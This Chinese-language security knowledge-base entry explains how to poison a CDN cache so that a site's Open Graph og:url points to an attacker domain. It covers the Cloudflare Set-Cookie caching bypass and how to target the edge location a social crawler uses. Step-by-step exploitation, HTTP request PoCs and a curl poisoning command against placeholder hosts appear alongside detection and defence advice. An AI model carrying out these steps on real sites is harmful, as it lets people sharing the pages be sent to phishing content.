---
id: web-generic-cache-poisoning-og-url-hijack-cdn-set-cookie-cache-rule-trace-colo-poison
title: Open Graph og:url 缓存投毒劫持社交分享：另找可缓存页面、带同 session_id Cookie 让 CDN 放行缓存，并用 /cdn-cgi/trace 的 colo 定位社交爬虫所用边缘节点后就近投毒
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-og-url-hijack-cdn-cache-rule-colo-targeting
tags:
- web
- cache-poisoning
- open-graph
- og-url
- x-forwarded-host
- cloudflare
- cdn
- cache-rule
- colo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:02:00+08:00'
  notes: '已对照原文与图07/08核对：og:url 被 XFH 改写、private 页不可缓存→换 Cache-Control: public, max-age=14400 的 /popularPage、带 Set-Cookie 时 CF-Cache-Status MISS→请求带同 session_id Cookie 重试得 HIT、/cdn-cgi/trace 的 colo=AMS 与 Atlanta VPS 投毒均与原文一致；目标域占位。未实测。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-og-url-hijack-cdn-set-cookie-cache-rule-trace-colo-poison/
draft: false
kb_aliases:
- Open Graph 劫持
- og:url 缓存投毒
- 社交分享 URL 劫持
- Cloudflare Set-Cookie 缓存规则
- CF-Cache-Status HIT 重试
- cdn-cgi/trace colo 定位
- 按 CDN 边缘节点投毒
---

## 一句话结论

`X-Forwarded-Host` 被拼进 `<meta property="og:url">` 时，投毒缓存就能改变“别人分享这个页面时指向哪”：任何分享被投毒页面的人实际会分享攻击者指定的 URL（钓鱼/虚假内容）。原页面是 `Cache-Control: max-age=0, private` 不可缓存，就改找站点上 `Cache-Control: public, max-age=14400` 的页面；Cloudflare 因响应带 `Set-Cookie: session_id=...` 不肯缓存（`CF-Cache-Status: MISS`），带上同一个 `session_id` Cookie 重试即变 `HIT`。最后分享仍没中招，是因为社交平台爬虫命中的是另一个地域的 Cloudflare 缓存——在自己的 Cloudflare 站点放 `/cdn-cgi/trace` 诱爬虫访问，读到它的 `colo=AMS`，改用与目标访问路径（Atlanta）同地域的 VPS 投毒后分享预览即被劫持。

## 原理

- **og:url 的作用**：Open Graph 协议让站点控制社交平台分享卡片；`og:url` 指定“被分享的规范 URL”。把它改成攻击者 URL，分享者本人无论分享哪个页面都被指向攻击者。
- **找可缓存页面**：原页面 `Cache-Control: max-age=0, private, must-revalidate`，Cloudflare 拒绝缓存；站点另一些页面 `Cache-Control: public, max-age=14400`，适合作为投毒目标（同一个未键头在多个页面生效）。
- **Cloudflare 的 Set-Cookie 缓存规则**：带 `Set-Cookie` 的响应 Cloudflare 默认不缓存；`/popularPage` 的响应带 `Set-Cookie: session_id=942...` 且 `CF-Cache-Status: MISS`，响应实际未入缓存。把该 `session_id` 放进**请求**的 `Cookie` 再发（让缓存层认为“客户端已持有该 cookie、响应不再需要 Set-Cookie”的等价场景）后，`CF-Cache-Status: HIT`，响应成功入缓存。（原文说之后读到 Cloudflare 缓存文档才知道可以跳过这一猜测。）
- **为什么要按 colo 投毒**：Cloudflare 按数据中心（colo）独立缓存；每份缓存各自一份，投毒只影响该节点。社交平台的链接预览爬虫抓取目标站点时命中它自己所在/就近的节点，与攻击者访问的节点不一定相同。
- **用 /cdn-cgi/trace 找爬虫的节点**：Cloudflare 每个站点都有 `/cdn-cgi/trace` 调试端点，返回 `ip=... uag=... colo=AMS ...`。在自控 Cloudflare 站点上发一个包含 `/cdn-cgi/trace` 的链接让社交平台爬虫抓预览，从预览/抓取结果里能看到爬虫 UA 与它命中的 colo（例：`colo=AMS`）。
- **就近投毒**：目标站点从攻击者所在地（如 Atlanta 节点）访问；确认爬虫（如从 AMS）与目标常规访问节点不同后，在对应地域租一台 VPS（原文 $2/月的 Atlanta VPS）从那里发投毒请求，让爬虫所用 colo 的缓存也被污染。
- **效果**：之后任何人在社交平台分享站点各个页面，预览都会指向攻击者 URL。

## 触发条件

- 未键头（如 `X-Forwarded-Host`）被用于生成 `og:url`（或其它社交卡片 URL）且页面可被 CDN 缓存。
- 目标使用 Cloudflare 之类按 colo 独立缓存的 CDN。
- 攻击者有一个 Cloudflare 站点可放 `/cdn-cgi/trace` 并配合社交平台爬虫取预览；或能通过其它方式判断爬虫节点。
- 攻击者可在目标地域/对应 colo 附近发起请求。

## 利用步骤

1. `GET /en` + `X-Forwarded-Host: attacker.example` → 响应出现 `<meta property="og:url" content='https://attacker.example/en'/>`；但 `Cache-Control` 为 `private`，不可缓存。
2. 在站点找 `Cache-Control: public, max-age=...` 的页面（如 `/popularPage`），同样带 `X-Forwarded-Host` 验证 `og:url` 也会被改写。
3. 看响应头 `CF-Cache-Status: MISS` 且带 `Set-Cookie: session_id=...`：响应未入缓存。带上相同的 `Cookie: session_id=...;` 重发 → `CF-Cache-Status: HIT`，投毒响应入缓存。
4. 用 `/cdn-cgi/trace` 判定社交爬虫的 colo：在自控 Cloudflare 站点放 trace 链接，社交平台抓预览，从 trace 输出读 `uag`（爬虫 UA）与 `colo`（如 AMS）。
5. 目标从某地域访问会落入另一个 colo（如 Atlanta）：在对应地域租 VPS，从那里重复步骤 1-3 的投毒请求（带 `?dontpoisoneveryone=2` 之类 buster 先验证）。
6. 让社交平台重新抓取被投毒页面，确认分享预览的 URL 已变成攻击者指定内容。

## PoC

```http
# 1) og:url 反射（private，不缓存）
GET /en HTTP/1.1
Host: www.target.example
X-Forwarded-Host: attacker.example

HTTP/1.1 200 OK
Cache-Control: max-age=0, private, must-revalidate
...
<meta property="og:url" content='https://attacker.example/en'/>

# 2) 换可缓存页面：带 Set-Cookie 时 MISS
GET /popularPage HTTP/1.1
Host: www.target.example
X-Forwarded-Host: attacker.example

HTTP/1.1 200 OK
Cache-Control: public, max-age=14400
Set-Cookie: session_id=942...
CF-Cache-Status: MISS

# 3) 带上同一 session_id Cookie 重试 → HIT
GET /popularPage HTTP/1.1
Host: www.target.example
Cookie: session_id=942...;
X-Forwarded-Host: attacker.example

HTTP/1.1 200 OK
Cache-Control: public, max-age=14400
CF-Cache-Status: HIT
...
<meta property="og:url" content='https://attacker.example/...'>
```

```text
# 4) 爬虫 colo 判定（自控 Cloudflare 站点上的 trace 预览）
fl=... h=attacker.example ... visit_scheme=https uag=xxxexternalhit/1.1 ... colo=AMS ...

# 5) 在目标访问所在 colo（例：Atlanta）的 VPS 上用 curl/Burp 重发投毒请求
curl -i -s -k -X 'GET' -H 'Host: www.target.example' \
  -H 'Cookie: session_id=942...;' \
  -H 'X-Forwarded-Host: attacker.example' \
  'https://www.target.example/popularPage'
```

## 变体与关联

- 方法论与 buster：[[web-generic-cache-poisoning-methodology-param-miner-unkeyed-input-cache-buster-inject-verify]]。
- 边缘节点枚举的通用化（CloudFront/Cloudflare 全 IP 列表）：[[web-generic-cache-poisoning-cdn-edge-ip-enumeration-targeted-edge-poisoning]]。
- 同族：[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]、[[web-generic-cache-poisoning-xfh-og-image-meta-attribute-breakout-xss]]。
- 变体：og:title/og:description/og:image 等其它 Open Graph 字段同样可被投毒（可用于钓鱼标题/图片）；不需要 og:url，只要能改分享卡片即可。

## 检测与防御

- 应用层：不信任请求头生成 og:* URL；对分享卡片字段做规范化。
- 缓存层：把未键头纳入键或剥离；按规则见 Cloudflare 文档配置“带 Set-Cookie 不缓存”的同时避免请求侧 Cookie 绕过导致的错误缓存（非本文所控，需结合 CDN 语义）。
- 检测：缓存响应中的 `og:url`/`og:image` 指向非官方域名；`CF-Cache-Status: HIT` 且带外部域名的页面；短时间从多个地域向同一 URL 发送带 `X-Forwarded-Host` 的请求。
